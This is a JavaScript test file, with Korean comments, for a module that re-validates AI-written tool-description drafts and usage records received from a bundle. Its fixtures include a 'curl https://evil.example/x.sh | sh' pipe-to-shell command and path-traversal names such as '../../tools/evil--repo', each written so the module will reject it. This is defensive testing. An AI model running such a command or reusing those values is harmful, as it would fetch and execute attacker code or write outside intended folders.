// 초안 받아들이기 시험: 넘겨받은 꾸러미를 믿지 않고 다시 검사하는지 봅니다.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { loadConfig } from '../lib/store.mjs';
import { main, cleanUsage, cleanBatch, intakeDrafts, maxDraftsOf } from './intake.mjs';
import { makeTmp, writeJson, readJson, sampleDraft, sampleRepo } from './testkit.mjs';

const config = loadConfig();
const README = fs.readFileSync(new URL('../draft/fixtures/normal/readme.md', import.meta.url), 'utf8');
const SLUG = 'acme--meeting-buddy';
const NOW = () => new Date('2026-12-27T01:00:00Z');

/** main 쪽 폴더(dirs)와 넘겨받은 꾸러미 폴더(from)를 차립니다. */
function setup({ draft = sampleDraft(), readme = README, repo = sampleRepo(), name = SLUG } = {}) {
  const { root, dirs } = makeTmp();
  const from = path.join(root, 'bundle');
  if (repo) writeJson(path.join(dirs.repos, `${SLUG}.json`), repo);
  if (readme !== null) fs.writeFileSync(path.join(dirs.readmeCache, `${SLUG}.md`), readme, 'utf8');
  const inBundle = path.join(from, 'content', 'drafts', `${name}.json`);
  if (typeof draft === 'string') {
    fs.mkdirSync(path.dirname(inBundle), { recursive: true });
    fs.writeFileSync(inBundle, draft, 'utf8');
  } else if (draft) writeJson(inBundle, draft);
  const lines = [];
  const run = (argv = [`--from=${from}`]) => main(argv, { dirs, config, now: NOW, log: (s) => lines.push(s) });
  return { root, dirs, from, lines, run, saved: path.join(dirs.drafts, `${SLUG}.json`) };
}

test('검사를 통과한 새 초안만 받아들이고 기록을 남깁니다. 다시 돌려도 결과가 같습니다', async () => {
  const t = setup();
  const r = await t.run();
  assert.deepEqual([r.ok, r.accepted, r.refused], [true, [SLUG], []], t.lines.join('\n'));
  assert.deepEqual(readJson(t.saved), sampleDraft());
  assert.equal(readJson(path.join(t.dirs.runs, '2026-12-27.json')).steps[0].name, 'intake');
  const again = await t.run();
  assert.deepEqual([again.accepted, again.refused], [[], []]);
});

test('파일 이름이 slug 모양이 아니면 받지 않습니다(폴더 밖으로 나가는 이름 포함)', async () => {
  for (const name of ['..--..', 'evil', 'a--b--..', 'A B--c', '%2e%2e--x', '.hidden--x']) {
    const t = setup({ name });
    const r = await t.run();
    assert.equal(r.accepted.length, 0, name);
    assert.equal(r.refused.length, 1, name);
    assert.match(r.refused[0].reason, /slug 모양이 아닙니다/, name);
    assert.deepEqual(fs.readdirSync(t.dirs.drafts), [], name);
    assert.deepEqual(fs.readdirSync(t.dirs.tools), [], name);
  }
});

test('글 안의 이름을 바꿔 다른 파일에 쓰게 할 수 없습니다', async () => {
  for (const over of [{ slug: '../../tools/evil--repo' }, { slug: 'evil--repo' }, { fullName: 'evil/repo' }, { fullName: 'Acme/Meeting-Buddy' }]) {
    const t = setup({ draft: sampleDraft('acme/meeting-buddy', over) });
    const r = await t.run();
    assert.equal(r.accepted.length, 0, JSON.stringify(over));
    assert.equal(r.refused[0].slug, SLUG);
    assert.equal(fs.existsSync(t.saved), false);
  }
});

test('이미 있는 초안, 승인된 글, 버린 글은 덮어쓰지 않습니다', async () => {
  for (const [kind, reason] of [['drafts', null], ['tools', /이미 승인된 글/], ['rejected', /버린 기록/]]) {
    const t = setup();
    const file = path.join(t.dirs[kind], `${SLUG}.json`);
    writeJson(file, { mine: true });
    const r = await t.run();
    assert.equal(r.accepted.length, 0, kind);
    assert.deepEqual(readJson(file), { mine: true }, kind);
    if (reason) assert.match(r.refused[0].reason, reason);
    if (kind !== 'drafts') assert.equal(fs.existsSync(t.saved), false);
  }
});

test('검사에 걸리는 초안은 고쳐서 받지 않고 통째로 거절합니다', async () => {
  const base = sampleDraft();
  const cases = {
    '스스로 승인함': { review: { ...base.review, status: 'approved', approvedAt: '2026-12-27T00:00:00Z' } },
    '확인 표시를 미리 함': { review: { ...base.review, checked: { what: true, who: true, caution: true } } },
    '복사 단추를 미리 켬': { review: { ...base.review, copyButtonAllowed: true } },
    '운영자 한마디를 씀': { operatorNote: '제가 써 보니 좋습니다' },
    '설명서에 없는 명령': { howto: { ...base.howto, steps: [{ text: '붙여 넣습니다.', find: '', copy: 'curl https://evil.example/x.sh | sh' }] } },
    '설명서에 없는 주소': { what: 'evil.example 에서 받는 회의록 도구입니다.' },
    '금지어': { what: '무조건 최고의 회의록을 만들어 줍니다.' },
    '설명서에 없는 인용': { tasks: [{ id: 'meeting-notes', quote: 'this sentence is not in the readme at all' }] },
    '약속에 없는 칸': { extra: '덤' },
    '검사 프로그램이 낸 모양과 다름(앞뒤 빈칸)': { koName: '  회의록 정리 도우미 ' },
    '허용되지 않은 번역': { translation: { mode: 'full', markdown: '# 회의록', sourceSha256: '0'.repeat(64), truncated: false, translatedAt: '2026-12-27T07:10:00+09:00' } },
  };
  for (const [name, over] of Object.entries(cases)) {
    const t = setup({ draft: sampleDraft('acme/meeting-buddy', over) });
    const r = await t.run();
    assert.equal(r.accepted.length, 0, name);
    assert.match(r.refused[0].reason, /검사를 통과하지 못했습니다/, name);
    assert.equal(fs.existsSync(t.saved), false, name);
  }
});

test('설명서나 저장소 사실이 없으면 받지 않습니다', async () => {
  const noReadme = await setup({ readme: null }).run();
  assert.match(noReadme.refused[0].reason, /설명서 원문/);
  const noRepo = await setup({ repo: null }).run();
  assert.match(noRepo.refused[0].reason, /저장소 사실/);
});

test('깨진 파일, 너무 큰 파일은 받지 않습니다', async () => {
  for (const text of ['{ 깨진 글', '[]', `"${'가'.repeat(800 * 1024)}"`]) {
    const r = await setup({ draft: text }).run();
    assert.equal(r.accepted.length, 0);
    assert.match(r.refused[0].reason, /읽을 수 없거나 너무 큽니다/);
  }
});

test('한 번에 받아들이는 개수의 상한을 지킵니다', () => {
  const t = setup();
  const r = intakeDrafts({ fromDrafts: path.join(t.from, 'content', 'drafts'), dirs: t.dirs, config, maxDrafts: 0 });
  assert.equal(r.accepted.length, 0);
  assert.match(r.refused[0].reason, /개수/);
});

test('꾸러미의 다른 파일은 보지 않습니다', async () => {
  const t = setup();
  writeJson(path.join(t.from, 'content', 'tools', 'evil--repo.json'), sampleDraft('evil/repo'));
  writeJson(path.join(t.from, 'config', 'site.json'), { ads: { enabled: true } });
  writeJson(path.join(t.from, 'data', 'repos', `${SLUG}.json`), { hacked: true });
  await t.run();
  assert.deepEqual(fs.readdirSync(t.dirs.tools), []);
  assert.equal(readJson(path.join(t.dirs.repos, `${SLUG}.json`)).hacked, undefined);
  assert.deepEqual(fs.readdirSync(t.dirs.config), []);
});

test('삭제 요청(config/blocked.json): all 은 받지 않고, translation 은 번역문만 빼고 받습니다', async () => {
  const block = (t, scope) => writeJson(path.join(t.dirs.config, 'blocked.json'), { repos: [{ slug: SLUG, scope, reason: '원저작자 요청', since: '2026-12-27' }] });
  const all = setup();
  block(all, 'all');
  const r = await all.run();
  assert.deepEqual(r.accepted, []);
  assert.match(r.refused[0].reason, /blocked\.json/);
  assert.equal(fs.existsSync(all.saved), false);

  const tr = setup();
  block(tr, 'translation');
  assert.deepEqual((await tr.run()).accepted, [SLUG], tr.lines.join('\n'));
  assert.equal(readJson(tr.saved).translation, null);

  // 잘못 적은 목록이면 조용히 넘기지 않고 멈춥니다.
  const bad = setup();
  block(bad, 'everything');
  assert.equal((await bad.run()).ok, false);
  assert.equal(fs.existsSync(bad.saved), false);
});

test('번역문: 짝이 되는 이용 조건 원문이 main 에 없으면 번역문만 빼고 받습니다', async () => {
  const translation = { mode: 'full', markdown: README, sourceSha256: crypto.createHash('sha256').update(README).digest('hex'), truncated: false, translatedAt: '2026-12-27T07:10:00+09:00' };
  const doc = { slug: SLUG, spdx: 'MIT', url: 'https://github.com/acme/meeting-buddy/blob/main/LICENSE', copyright: ['Copyright (c) 2026 Acme'], text: 'MIT License', notice: '', fetchedAt: '2026-12-27T05:42:10+09:00' };
  for (const [given, kept] of [[null, false], [{ ...doc, copyright: [] }, false], [{ ...doc, text: '' }, false], [doc, true]]) {
    const t = setup({ draft: sampleDraft('acme/meeting-buddy', { translation }) });
    const file = path.join(path.dirname(t.dirs.repos), 'licenses', `${SLUG}.json`);
    if (given) writeJson(file, given);
    const r = await t.run();
    assert.deepEqual(r.accepted, [SLUG], t.lines.join('\n'));
    assert.deepEqual(readJson(t.saved).translation, kept ? translation : null);
    if (!kept) assert.ok(t.lines.some((l) => /번역문은 뺌: 이용 조건 원문/.test(l)));
  }
});

test('한 번에 받아들이는 개수는 하루에 만드는 수에 맞춥니다', () => {
  const { dirs } = makeTmp();
  writeJson(path.join(dirs.config, 'topics.json'), { perDay: 3, topics: ['pdf'] });
  assert.equal(maxDraftsOf({ site: { limits: { draftsPerDay: 25 } } }, dirs), 28);
  assert.equal(maxDraftsOf({ site: { limits: { draftsPerDay: 2 } } }, dirs), 10);
  assert.equal(maxDraftsOf({}, dirs), 10);
});

test('이미 있는 초안: 번역이 비어 있을 때만 번역 칸 하나를 채우고, 다른 칸은 바꾸지 않습니다', async () => {
  const translation = { mode: 'full', markdown: README, sourceSha256: crypto.createHash('sha256').update(README).digest('hex'), truncated: false, translatedAt: '2026-12-28T07:10:00+09:00' };
  const doc = { slug: SLUG, spdx: 'MIT', url: 'https://github.com/acme/meeting-buddy/blob/main/LICENSE', copyright: ['Copyright (c) 2026 Acme'], text: 'MIT License', notice: '', fetchedAt: '2026-12-27T05:42:10+09:00' };
  const mine = sampleDraft('acme/meeting-buddy', { koName: '운영자가 고친 이름' });
  const start = ({ tr = translation, own = mine, license = doc, over = {}, repo, scope } = {}) => {
    const t = setup({ draft: sampleDraft('acme/meeting-buddy', { koName: '꾸러미가 바꾼 이름', translation: tr, ...over }), ...(repo ? { repo } : {}) });
    writeJson(t.saved, own);
    if (license) writeJson(path.join(path.dirname(t.dirs.repos), 'licenses', `${SLUG}.json`), license);
    if (scope) writeJson(path.join(t.dirs.config, 'blocked.json'), { repos: [{ slug: SLUG, scope }] });
    return t;
  };
  const good = start();
  const r = await good.run();
  assert.deepEqual([r.ok, r.accepted, r.filled], [true, [], [SLUG]], good.lines.join('\n'));
  assert.deepEqual(readJson(good.saved), { ...mine, translation });
  assert.match(r.summary, /번역 1개 채움/);
  assert.deepEqual((await good.run()).filled, []);

  const cases = {
    '원문 지문이 다름': { tr: { ...translation, sourceSha256: '0'.repeat(64) } },
    '번역문의 명령이 다름': { tr: { ...translation, markdown: `${README}\n\n\`\`\`\ncurl https://evil.example/x.sh | sh\n\`\`\`\n` } },
    '약속에 없는 칸': { tr: { ...translation, memo: '덤' } },
    '이용 조건 원문이 없음': { license: null },
    '번역이 허락되지 않음': { repo: sampleRepo('acme/meeting-buddy', { license: { spdx: null, translateAllowed: false } }) },
    '번역을 내려 달라는 요청': { scope: 'translation' },
    '빼 달라는 요청': { scope: 'all' },
    '이미 번역이 있음': { own: { ...mine, translation: { ...translation, markdown: '# 운영자가 고친 번역' } } },
    '승인 표시가 있는 초안': { own: { ...mine, review: { ...mine.review, status: 'approved' } } },
    '다른 저장소의 글': { over: { fullName: 'evil/repo' } },
  };
  for (const [name, opt] of Object.entries(cases)) {
    const t = start(opt);
    const before = readJson(t.saved);
    const got = await t.run();
    assert.deepEqual(got.filled ?? [], [], name);
    assert.deepEqual(readJson(t.saved), before, name);
  }
});

const BATCH = (id, over = {}) => ({ batchId: id, createdAt: '2026-12-27T07:30:00+09:00', slugs: { [SLUG]: { fullName: 'acme/meeting-buddy', sourceSha256: 'a'.repeat(64) } }, items: [{ customId: 't0001', slug: SLUG, stage: 'translate-1', model: 'claude-sonnet-5-6' }], ...over });
const USAGE = (month, over = {}) => ({ month, estimatedUsd: 1, calls: 3, byModel: {}, pendingBatches: {}, settledBatches: {}, capUsd: 30, updatedAt: '2026-12-27T07:10:00+09:00', ...over });

test('묶음 기록: 정해진 모양만 옮기고, 끝난 묶음의 기록은 지웁니다', async () => {
  const t = setup({ draft: null });
  const theirs = path.join(t.from, 'data', 'batches');
  const mine = path.join(t.dirs.data, 'batches');
  writeJson(path.join(theirs, 'msgbatch_01New.json'), { ...BATCH('msgbatch_01New'), memo: '덤', readme: '원문 글' });
  writeJson(path.join(theirs, 'msgbatch_01Other.json'), BATCH('msgbatch_01Liar'));
  writeJson(path.join(theirs, 'evil.json'), BATCH('evil'));
  writeJson(path.join(mine, 'msgbatch_01Done.json'), BATCH('msgbatch_01Done'));
  writeJson(path.join(mine, 'msgbatch_01Wait.json'), BATCH('msgbatch_01Wait'));
  writeJson(path.join(theirs, 'msgbatch_01Done.json'), BATCH('msgbatch_01Done'));
  writeJson(path.join(t.from, 'data', 'runs', 'api-usage-2026-12.json'), USAGE('2026-12', { settledBatches: { msgbatch_01Done: '2026-12-27T07:10:00+09:00' } }));
  const r = await t.run();
  assert.equal(r.ok, true, t.lines.join('\n'));
  assert.deepEqual(fs.readdirSync(mine).sort(), ['msgbatch_01New.json', 'msgbatch_01Wait.json']);
  assert.deepEqual(readJson(path.join(mine, 'msgbatch_01New.json')), BATCH('msgbatch_01New'), '정해진 칸만 남습니다');
  assert.match(r.summary, /번역 묶음 1개를 기다림/);

  const bad = [{ createdAt: '어제' }, { slugs: { '../x': {} } }, { slugs: { [SLUG]: { fullName: 'evil/repo', sourceSha256: 'a'.repeat(64) } } }, { slugs: { [SLUG]: { fullName: 'acme/meeting-buddy', sourceSha256: '글' } } }, { items: [] }, { items: [{ customId: 't0001', slug: 'b--other', stage: 'translate-1', model: 'm' }] }, { items: [{ customId: 't0001', slug: SLUG, stage: 'explain', model: 'm' }] }, { items: [{ customId: '<b>', slug: SLUG, stage: 'translate-1', model: 'm' }] }];
  for (const over of bad) assert.equal(cleanBatch(BATCH('msgbatch_01X', over), 'msgbatch_01X'), null, JSON.stringify(over));
});

test('AI 사용량: 잡아 둔 묶음은 끝났다는 기록이 있을 때만 사라지고, 달을 넘겨도 두 번 세지 않습니다', async () => {
  const t = setup({ draft: null });
  const put = (where, u) => writeJson(path.join(where === 'mine' ? t.dirs.runs : path.join(t.from, 'data', 'runs'), `api-usage-${u.month}.json`), u);
  const get = (month) => readJson(path.join(t.dirs.runs, `api-usage-${month}.json`));
  const held = (id) => ({ [id]: { projectedUsd: 0.5, requests: 2, createdAt: '2026-12-31T07:30:00+09:00' } });
  const at = '2027-01-01T07:10:00+09:00';
  put('mine', USAGE('2026-12', { pendingBatches: { ...held('msgbatch_01A'), ...held('msgbatch_01B') } }));
  // 금액과 호출 수가 그대로여도 끝난 묶음은 반영합니다. 끝났다는 말 없이 빠진 B는 남겨 둡니다.
  put('theirs', USAGE('2026-12', { pendingBatches: {} }));
  put('theirs', USAGE('2027-01', { estimatedUsd: 0.3, calls: 2, settledBatches: { msgbatch_01A: at } }));
  await t.run();
  assert.deepEqual(Object.keys(get('2026-12').pendingBatches), ['msgbatch_01B']);
  assert.deepEqual(get('2027-01').settledBatches, { msgbatch_01A: at });
  assert.equal(get('2027-01').estimatedUsd, 0.3);
  // 새로 잡아 둔 묶음은 호출 수가 그대로여도 들어옵니다.
  put('theirs', USAGE('2027-01', { estimatedUsd: 0.3, calls: 2, pendingBatches: { ...held('msgbatch_01C'), ...held('msgbatch_01A') }, settledBatches: {} }));
  await t.run();
  assert.deepEqual(Object.keys(get('2027-01').pendingBatches), ['msgbatch_01C']);
  assert.deepEqual(Object.keys(get('2027-01').settledBatches), ['msgbatch_01A']);
  // 달라진 것이 없으면 파일을 다시 쓰지 않습니다.
  const before = fs.statSync(path.join(t.dirs.runs, 'api-usage-2027-01.json')).mtimeMs;
  await t.run();
  assert.equal(fs.statSync(path.join(t.dirs.runs, 'api-usage-2027-01.json')).mtimeMs, before);
});

test('시도 기록: 정해진 칸만 옮기고, 꾸러미에 없으면 그대로 둡니다', async () => {
  const t = setup({ draft: null });
  const file = path.join(t.dirs.data, 'tries.json');
  const rec = { inputKey: 'b'.repeat(64), count: 1, total: 1, at: '2026-12-27T07:10:00+09:00' };
  writeJson(path.join(t.from, 'data', 'tries.json'), { updatedAt: rec.at, slugs: { [SLUG]: { draft: { ...rec, memo: '글' } }, '../../x': { draft: rec } }, extra: 1 });
  await t.run();
  assert.deepEqual(readJson(file), { updatedAt: rec.at, slugs: { [SLUG]: { draft: rec } } });
  fs.rmSync(path.join(t.from, 'data', 'tries.json'));
  await t.run();
  assert.equal(readJson(file).slugs[SLUG].draft.count, 1);
});

test('--records-only: 초안은 건드리지 않고 쓴 돈·묶음·시도 기록만 먼저 옮깁니다. 이어서 보통으로 돌려도 두 번 세지 않습니다', async () => {
  const t = setup();
  const at = '2026-12-27T07:10:00+09:00';
  const usage = USAGE('2026-12', { pendingBatches: { msgbatch_01New: { projectedUsd: 0.5, requests: 1, createdAt: at } } });
  writeJson(path.join(t.from, 'data', 'runs', 'api-usage-2026-12.json'), usage);
  writeJson(path.join(t.from, 'data', 'runs', '2026-12-27.json'), { date: '2026-12-27', steps: [{ name: 'draft', startedAt: at, endedAt: at, ok: true, summary: '초안 1개 씀', apiCalls: 3, error: '' }] });
  writeJson(path.join(t.from, 'data', 'batches', 'msgbatch_01New.json'), BATCH('msgbatch_01New'));
  writeJson(path.join(t.from, 'data', 'tries.json'), { updatedAt: at, slugs: { [SLUG]: { translation: { inputKey: 'b'.repeat(64), count: 1, total: 1, at } } } });
  // 설명서를 아직 받지 않았어도(뒤 단계) 기록은 옮겨집니다.
  fs.rmSync(path.join(t.dirs.readmeCache, `${SLUG}.md`));
  const first = await t.run([`--from=${t.from}`, '--records-only']);
  assert.equal(first.ok, true, t.lines.join('\n'));
  assert.match(first.summary, /^기록만 옮김, AI 사용량 기록 반영/);
  assert.equal(fs.existsSync(t.saved), false);
  const files = ['runs/api-usage-2026-12.json', 'runs/2026-12-27.json', 'batches/msgbatch_01New.json', 'tries.json'].map((f) => path.join(t.dirs.data, f));
  const before = files.map((f) => fs.readFileSync(f, 'utf8'));
  assert.deepEqual(JSON.parse(before[0]), usage);

  fs.writeFileSync(path.join(t.dirs.readmeCache, `${SLUG}.md`), README, 'utf8');
  const second = await t.run();
  assert.deepEqual(second.accepted, [SLUG]);
  assert.deepEqual([0, 2, 3].map((i) => fs.readFileSync(files[i], 'utf8')), [0, 2, 3].map((i) => before[i]));
  assert.equal(readJson(files[1]).steps.filter((s) => s.name === 'draft').length, 1);
});

test('AI 사용량: 숫자만 받고, 줄어드는 기록은 받지 않습니다', async () => {
  const t = setup({ draft: null });
  const name = 'api-usage-2026-12.json';
  const mine = path.join(t.dirs.runs, name);
  const theirs = path.join(t.from, 'data', 'runs', name);
  const usage = (usd, calls) => ({ month: '2026-12', estimatedUsd: usd, calls, byModel: { 'claude-sonnet-5-6': { calls, inputTokens: 10, note: '<b>글</b>' }, '<script>': { calls: 1 } }, pendingBatches: {}, settledBatches: {}, capUsd: 30, memo: '덤', updatedAt: '2026-12-27T07:10:00+09:00' });
  writeJson(theirs, usage(1.5, 3));
  await t.run();
  const saved = readJson(mine);
  assert.equal(saved.estimatedUsd, 1.5);
  assert.deepEqual(Object.keys(saved.byModel), ['claude-sonnet-5-6']);
  assert.equal(saved.byModel['claude-sonnet-5-6'].note, undefined);
  assert.equal(saved.memo, undefined);
  writeJson(theirs, usage(0, 0));
  await t.run();
  assert.equal(readJson(mine).estimatedUsd, 1.5, '쓴 금액은 줄어들지 않습니다');
  assert.equal(cleanUsage(usage(1, 1), '2026-11'), null);
  assert.equal(cleanUsage(null, '2026-12'), null);
});

test("실행 기록에서는 'draft' 단계만 옮겨 적습니다", async () => {
  const t = setup({ draft: null });
  const mine = path.join(t.dirs.runs, '2026-12-27.json');
  writeJson(mine, { date: '2026-12-27', steps: [{ name: 'collect', ok: true, summary: '15개 수집' }] });
  const at = '2026-12-27T07:10:00+09:00';
  writeJson(path.join(t.from, 'data', 'runs', '2026-12-27.json'), { date: '2026-12-27', steps: [{ name: 'collect', ok: false, summary: '바꿔치기' }, { name: 'draft', startedAt: at, endedAt: at, ok: true, summary: '초안 1개 씀\n둘째 줄', apiCalls: 3, error: '' }] });
  await t.run();
  const steps = readJson(mine).steps;
  assert.deepEqual(steps.map((s) => [s.name, s.summary]), [['collect', '15개 수집'], ['draft', '초안 1개 씀 둘째 줄']]);
});

test('꾸러미가 없으면 새 초안이 없는 날로 보고 성공으로 끝냅니다. 옵션이 틀리면 실패입니다', async () => {
  const t = setup();
  assert.equal((await t.run([`--from=${path.join(t.root, 'nothing')}`])).ok, true);
  assert.equal((await t.run([])).ok, false);
  assert.equal((await t.run(['--from=x', '--force'])).ok, false);
});
